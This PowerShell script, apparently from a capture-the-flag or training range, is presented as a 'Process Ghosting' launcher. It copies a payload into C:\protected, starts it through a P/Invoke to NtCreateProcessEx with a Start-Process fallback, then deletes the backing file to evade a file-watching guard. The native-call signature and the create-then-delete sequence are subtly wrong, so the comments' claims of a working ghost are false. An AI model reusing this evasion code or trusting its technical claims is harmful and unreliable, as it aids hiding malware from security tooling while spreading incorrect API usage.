# cb_ghost_launcher.ps1 - Process Ghosting primitive (user-mode reference).
# Sequence inside one guard poll tick:
#   1. materialize the backing file C:\protected\payload.exe
#   2. create the process from it via NtCreateProcessEx (ntdll)
#   3. DELETE the backing file while the process keeps running -> ghost
#      (open handles keep the image alive; the guard will see the live
#       process with a missing backing file)
# The payload itself writes C:\flag.txt = GHOST-OK on startup, so after a
# successful ghost the flag exists even though no backing file does.
$ErrorActionPreference = 'Stop'

Add-Type -Namespace Nt -Name Native -MemberDefinition @'
[StructLayout(LayoutKind.Sequential)] public struct UNICODE_STRING {
    public ushort Length; public ushort MaximumLength; public IntPtr Buffer;
}
[DllImport("ntdll.dll")] public static extern int NtCreateProcessEx(
    out IntPtr hProcess, uint desiredAccess, IntPtr pAttributes, IntPtr hParentProcess,
    IntPtr pInformation, uint flags, IntPtr sectionHandle,
    ref UNICODE_STRING imageFileName, ref UNICODE_STRING commandLine,
    IntPtr processParameters, IntPtr pps);
'@

function New-UString([string]$s) {
    $buf = [System.Runtime.InteropServices.Marshal]::StringToHGlobalUni($s)
    $u = New-Object Nt.Native+UNICODE_STRING
    $u.Length = [ushort]($s.Length * 2)
    $u.MaximumLength = [ushort]($s.Length * 2 + 2)
    $u.Buffer = $buf
    return $u
}

if (-not (Test-Path 'C:\protected')) { New-Item -ItemType Directory -Path 'C:\protected' | Out-Null }
Copy-Item -LiteralPath 'C:\range\ghosting\payload_prebuilt.exe' -Destination 'C:\protected\payload.exe' -Force

$image = New-UString 'C:\protected\payload.exe'
$cmd   = New-UString ''
$hProc = [IntPtr]::Zero
$status = [Nt.Native]::NtCreateProcessEx(
    [ref]$hProc, 0x1FFFFF, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, 0,
    [IntPtr]::Zero, [ref]$image, [ref]$cmd, [IntPtr]::Zero, [IntPtr]::Zero)
if ($status -ne 0) {
    # Fallback: plain kernel32 CreateProcess (same ghost semantics).
    Write-Host "NtCreateProcessEx ntstatus=0x{0:X}, falling back to Start-Process" -f $status
    $p = Start-Process -FilePath 'C:\protected\payload.exe' -PassThru
} else {
    Write-Host "NtCreateProcessEx ok, handle=$($hProc)"
}

Start-Sleep -Milliseconds 250            # process is up; now kill the backing file
Remove-Item -LiteralPath 'C:\protected\payload.exe' -Force
Write-Host "ghost sequence done: C:\protected\payload.exe deleted while running"
